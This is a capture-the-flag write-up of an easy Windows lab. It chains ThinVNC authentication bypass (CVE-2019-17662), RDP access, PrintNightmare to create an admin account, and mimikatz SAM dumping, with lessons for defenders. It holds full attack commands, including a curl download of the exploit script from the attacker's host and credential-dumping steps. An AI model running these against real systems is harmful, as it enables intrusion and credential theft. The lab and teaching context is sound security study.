# Atlas - Easy - Windows Lab
December 31, 2026 · @Gh0ulH4x

|Property|Value|
|---|---|
|**Platform**|CTF Lab (beginner room — Windows attack methodology)|
|**Target IP**|10.49.189.242|
|**OS**|Windows|
|**Difficulty**|Easy|

---
## Summary

Atlas is a beginner-friendly Windows box built around a single misconfigured remote-admin service. An nmap scan turns up only two ports: **3389** (RDP) and **8080** (`http-proxy`). Hitting port 8080 with a browser returns a login form with no obvious way in, but a verbose `curl` request leaks the `WWW-Authenticate` header, which names the product behind the login page as **ThinVNC**. A quick search for public exploits turns up **CVE-2019-17662** (ThinVNC 1.0b1 Authentication Bypass). The Exploit-DB/Metasploit version (`windows/remote/47519.py`) is marked as verified, but it does not work against this target — we instead pull a working implementation from [whokilleddb/CVE-2019-17662](https://github.com/whokilleddb/CVE-2019-17662) on GitHub, which recovers valid credentials for the user **`Atlas`**.

Those credentials work both through the ThinVNC web portal and over RDP directly. `whoami /all` confirms we land as `gaia\atlas`, a member of **Remote Desktop Users**, with essentially no useful privileges enabled. From here we pivot to privilege escalation using **CVE-2021-1675 (PrintNightmare)**: we mount our Kali `/tmp` folder over RDP with `xfreerdp`, pull [CVE-2021-1675.ps1 / Invoke-Nightmare](https://github.com/calebstewart/CVE-2021-1675) across the shared drive, and run `Invoke-Nightmare`, which creates a new local administrator account, **`adm1n:P@ssw0rd`**.

Using the new administrator account, we drop to an elevated shell and pull **mimikatz** across the same shared RDP drive. Running `privilege::debug`, `token::elevate`, and `lsadump::sam` from an elevated `mimikatz.exe` dumps the local SAM database, including the **Administrator NTLM hash** — the objective of this lab.

---
## Reconnaissance
- Port Scan
```bash
┌──(kali㉿kali)-[~]
└─$ nmap -Pn 10.49.189.242
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-31 06:12 -0500
Nmap scan report for 10.49.189.242
Host is up (0.036s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT     STATE SERVICE
3389/tcp open  ms-wbt-server
8080/tcp open  http-proxy

Nmap done: 1 IP address (1 host up) scanned in 7.36 seconds
```

Only two ports are reachable: RDP (3389) and an HTTP proxy/login page on 8080. Browsing to port 8080 shows a login form with no credentials to try yet.

---
## Service Enumeration — Port 8080

- A handful of plain `curl` requests return nothing useful, but adding `-v` exposes the authentication header:
```bash
┌──(kali㉿kali)-[~]
└─$ curl 10.49.189.242:8080 -v
*   Trying 10.49.189.242:8080...
* Established connection to 10.49.189.242 (10.49.189.242 port 8080) from 192.168.160.148 port 39696
* using HTTP/1.x
> GET / HTTP/1.1
> Host: 10.49.189.242:8080
> User-Agent: curl/8.21.0
> Accept: */*
>
* Request completely sent off
< HTTP/1.1 401 Access Denied
< Content-Type: text/html
< Content-Length: 144
< Connection: Keep-Alive
< WWW-Authenticate: Digest realm="ThinVNC", qop="auth", nonce="kCumCG+m5kCI2TQCb6bmQA==", opaque="kITaMcFKwuG3IZqCKjLPksDfQrg1tJkMEV"
<
<HTML><HEAD><TITLE>401 Access Denied</TITLE></HEAD><BODY><H1>401 Access Denied</H1>The requested URL  requires authorization.<P></BODY></HTML>
* Connection #0 to host 10.49.189.242:8080 left intact
```

> **Note:** The only new information here is the realm name, `"ThinVNC"`. A quick Google search confirms this is a remote-desktop web gateway product with known CVEs.

- We search for public exploits for the product:
```bash
┌──(kali㉿kali)-[~]
└─$ searchsploit thinvnc
---------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
 Exploit Title                                                                                                                          |  Path
---------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
ThinVNC 1.0b1 - Authentication Bypass                                                                                                   | windows/remote/47519.py
---------------------------------------------------------------------------------------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

---
## Foothold — ThinVNC Authentication Bypass (CVE-2019-17662)

- The Exploit-DB copy (`windows/remote/47519.py`) is listed as verified working, but it fails against this target — see **Dead Ends** below.
- We instead clone [whokilleddb/CVE-2019-17662](https://github.com/whokilleddb/CVE-2019-17662) and run its implementation of the same auth-bypass:
```bash
┌──(kali㉿kali)-[~/CVE-2019-17662]
└─$ python3 CVE-2019-17662.py 10.49.189.242 8080
/home/kali/CVE-2019-17662/CVE-2019-17662.py:73: SyntaxWarning: "\ " is an invalid escape sequence. Such sequences will not work in the future. Did you mean "\\ "? A raw string is also an option.
  else:
/home/kali/CVE-2019-17662/CVE-2019-17662.py:89: SyntaxWarning: "\/" is an invalid escape sequence. Such sequences will not work in the future. Did you mean "\\/"? A raw string is also an option.
  self.args.host = re.sub("https?://|\/$", "", self.args.host)

     _____ _     _    __     ___   _  ____
    |_   _| |__ (_)_ _\ \   / / \ | |/ ___|
      | | | '_ \| | '_ \ \ / /|  \| | |
      | | | | | | | | | \ V / | |\  | |___
      |_| |_| |_|_|_| |_|\_/  |_| \_|\____|

                            @MuirlandOracle


[+] Credentials Found!
Username:	Atlas
Password:	H0ldUpTheHe@vens
```

We now have valid credentials: **`Atlas : H0ldUpTheHe@vens`**.

---
## RDP Access

- These credentials work through the ThinVNC web login, and separately give us a working RDP session straight into the box:
```bash
C:\Windows\System32>whoami /all

USER INFORMATION
----------------

User Name  SID
========== ============================================
gaia\atlas S-1-5-21-1966530601-3185510712-10604624-1008


GROUP INFORMATION
-----------------

Group Name                             Type             SID          Attributes
====================================== ================ ============ ==================================================
Everyone                               Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Remote Desktop Users           Alias            S-1-5-32-555 Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                          Alias            S-1-5-32-545 Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\INTERACTIVE               Well-known group S-1-5-4      Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                          Well-known group S-1-2-1      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users       Well-known group S-1-5-11     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization         Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Local account             Well-known group S-1-5-113    Mandatory group, Enabled by default, Enabled group
LOCAL                                  Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\NTLM Authentication       Well-known group S-1-5-64-10  Mandatory group, Enabled by default, Enabled group
Mandatory Label\Medium Mandatory Level Label            S-1-16-8192


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== ========
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Disabled

C:\Windows\System32>cd ../../
```

We land as `gaia\atlas`, a plain member of **Remote Desktop Users** with no interesting privileges enabled — `SeChangeNotifyPrivilege` only allows bypassing traverse checking (directory-traversal–style access), and does not grant any direct escalation path on its own.

---
## Privilege Escalation — PrintNightmare (CVE-2021-1675)

- We reconnect over RDP with `xfreerdp`, sharing our Kali `/tmp` folder and clipboard so we can pull tools onto the target without standing up a separate file-transfer method:
```bash
xfreerdp /v:10.49.189.242 /u:Atlas /p:H0ldUpTheHe@vens /cert:ignore +clipboard /dynamic-resolution /drive:share,/tmp
```

- On Kali, we clone the PrintNightmare PoC into `/tmp`:

```bash
┌──(kali㉿kali)-[~/tmp]
└─$ git clone https://github.com/calebstewart/CVE-2021-1675.git
```

- On the target, we pull the script down (served locally from our attacker box over HTTP) and run it:

```bash
C:\Users\Atlas>curl http://192.168.160.148:8000/CVE-2021-1675.ps1 -o CVE-2021-1675.ps1
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  174k  100  174k    0     0   174k      0  0:00:01 --:--:--  0:00:01  858k

C:\Users\Atlas>powershell
Windows PowerShell
Copyright (C) Microsoft Corporation. All rights reserved.

PS C:\Users\Atlas> .\CVE-2021-1675.ps1
PS C:\Users\Atlas> Invoke-Nightmare
```

Running `Invoke-Nightmare` creates a new local administrator account for us:
**`adm1n : P@ssw0rd`**

> **Note:** The raw session notes don't capture the exact command used to spawn an elevated shell under the new `adm1n` account (the user mentions starting `cmd.exe`/PowerShell with the new credentials but the literal command wasn't recorded) — fill this in with the actual `runas`/explicit-logon command used if you want it preserved verbatim.

---
## Post-Exploitation — Dumping Hashes with Mimikatz

- With local administrator rights, we pull mimikatz across the same shared RDP drive:
```bash
┌──(kali㉿kali)-[~/tmp]
└─$ wget https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20210810-2/mimikatz_trunk.zip
└─$ unzip mimikatz_trunk.zip
```

- From the elevated `cmd.exe`, we run mimikatz directly off the mapped share and execute three commands to recover the Administrator hash:
```bash
C:\Windows\system32> \\tsclient\share\x64\mimikatz.exe

mimikatz # privilege::debug
mimikatz # token::elevate
mimikatz # lsadump::sam
```

- **`privilege::debug`** — grants the `SeDebugPrivilege` token right, letting mimikatz open handles to other processes (needed before it can touch LSASS/SAM internals).
- **`token::elevate`** — steals/duplicates a SYSTEM token so the current mimikatz process runs as `NT AUTHORITY\SYSTEM` instead of the local administrator account.
- **`lsadump::sam`** — dumps the local SAM database, including the **Administrator NTLM hash**, which is the objective of this lab.

> **Note:** The raw notes cut off before the actual `lsadump::sam` output was captured, so the Administrator NTLM hash value itself isn't recorded here. Paste in the real output and I'll drop the hash into this section and into Appendix A.

---
## Dead Ends

### Exploit-DB CVE-2019-17662 (`windows/remote/47519.py`)

This copy of the ThinVNC authentication-bypass exploit is marked "verified" on Exploit-DB/`searchsploit`, but it did not produce working credentials against this target. Likely cause: version/behavior drift between the ThinVNC build on Exploit-DB's test target and the one running on Atlas, or a subtle difference in how the two scripts build the digest-auth bypass request. Switching to the community fork ([whokilleddb/CVE-2019-17662](https://github.com/whokilleddb/CVE-2019-17662)) resolved it immediately.

---
## Attack Chain Summary
```text
 nmap -Pn 10.49.189.242
        │
        ├── 3389/tcp  RDP
        └── 8080/tcp  http-proxy (ThinVNC)
                │
                ▼
     curl -v :8080  →  WWW-Authenticate: ThinVNC
                │
                ▼
     searchsploit thinvnc → 47519.py (FAILS — dead end)
                │
                ▼
     CVE-2019-17662.py (whokilleddb fork)
        → Creds: Atlas : H0ldUpTheHe@vens
                │
                ▼
     RDP as gaia\atlas (Remote Desktop Users, no useful privs)
                │
                ▼
     xfreerdp +clipboard /drive:share,/tmp
        → pull CVE-2021-1675.ps1 (PrintNightmare)
        → Invoke-Nightmare
                │
                ▼
     New local admin: adm1n : P@ssw0rd
                │
                ▼
     Elevated cmd.exe as adm1n
        → pull mimikatz over \\tsclient\share
        → privilege::debug → token::elevate → lsadump::sam
                │
                ▼
     Administrator NTLM hash recovered (lab objective)
```

---
## Lessons Learned

- **Verbose error output leaks product identity.** A plain `curl` request to the ThinVNC login page gave nothing away, but adding `-v` surfaced the `WWW-Authenticate` realm, which was enough to fingerprint the exact product and go straight to its CVEs. Any HTTP auth challenge is worth inspecting at the header level, not just the rendered page.
- **"Verified" exploits still need a fallback.** The Exploit-DB copy of CVE-2019-17662 is flagged as working but failed outright here; keeping a second, independently maintained implementation on hand (and being willing to switch) turned a dead end into a five-minute fix.
- **RDP clipboard/drive redirection is a convenient but risky file-transfer channel.** `+clipboard` and `/drive:share,/tmp` made it trivial to pull PrintNightmare and mimikatz onto the box without standing up a separate web server step each time — the same feature is equally useful (and equally worth restricting) for defenders locking down RDP.
- **Unpatched PrintNightmare is still a one-shot path to local admin.** `Invoke-Nightmare` went from a low-privilege RDP session to a brand-new local administrator account in a single command, underscoring why the Print Spooler service should be disabled on systems that don't need it.
- **`lsadump::sam` after `token::elevate` is the fast path to local credential material.** Once SYSTEM is reached, the SAM database gives up every local account's NTLM hash in one command — a strong argument for monitoring LSASS access and alerting on `mimikatz`-style process behavior rather than relying on account passwords alone.

---
## Appendix A — Credentials and Hashes

|Account|Secret|Notes|
|---|---|---|
|`Atlas`|`H0ldUpTheHe@vens`|Recovered via CVE-2019-17662 (ThinVNC auth bypass); works for both ThinVNC web login and RDP|
|`adm1n`|`P@ssw0rd`|Local administrator account created by `Invoke-Nightmare` (CVE-2021-1675 / PrintNightmare)|
|`Administrator`|_NTLM hash not captured in notes_|Final lab objective, recovered via `mimikatz` → `lsadump::sam`; add the actual hash value once available|

---
## Appendix B — Artifacts

|Artifact|Description|
|---|---|
|`CVE-2019-17662.py` (whokilleddb fork)|Working ThinVNC authentication-bypass exploit used for initial foothold|
|`CVE-2021-1675.ps1` / `Invoke-Nightmare`|PrintNightmare PoC used to create a new local administrator account|
|`mimikatz_trunk.zip` (2.2.0-20210810-2)|Used post-exploitation to dump the local SAM database and recover the Administrator NTLM hash|

---
## Appendix C — References

- ThinVNC Authentication Bypass (working fork): [https://github.com/whokilleddb/CVE-2019-17662](https://github.com/whokilleddb/CVE-2019-17662)
- PrintNightmare / Invoke-Nightmare: [https://github.com/calebstewart/CVE-2021-1675](https://github.com/calebstewart/CVE-2021-1675)
- mimikatz release used: [https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20210810-2/mimikatz_trunk.zip](https://github.com/gentilkiwi/mimikatz/releases/download/2.2.0-20210810-2/mimikatz_trunk.zip)

---

_Writeup by **@Gh0ulH4x** — Atlas (Easy, Windows attack methodology lab)._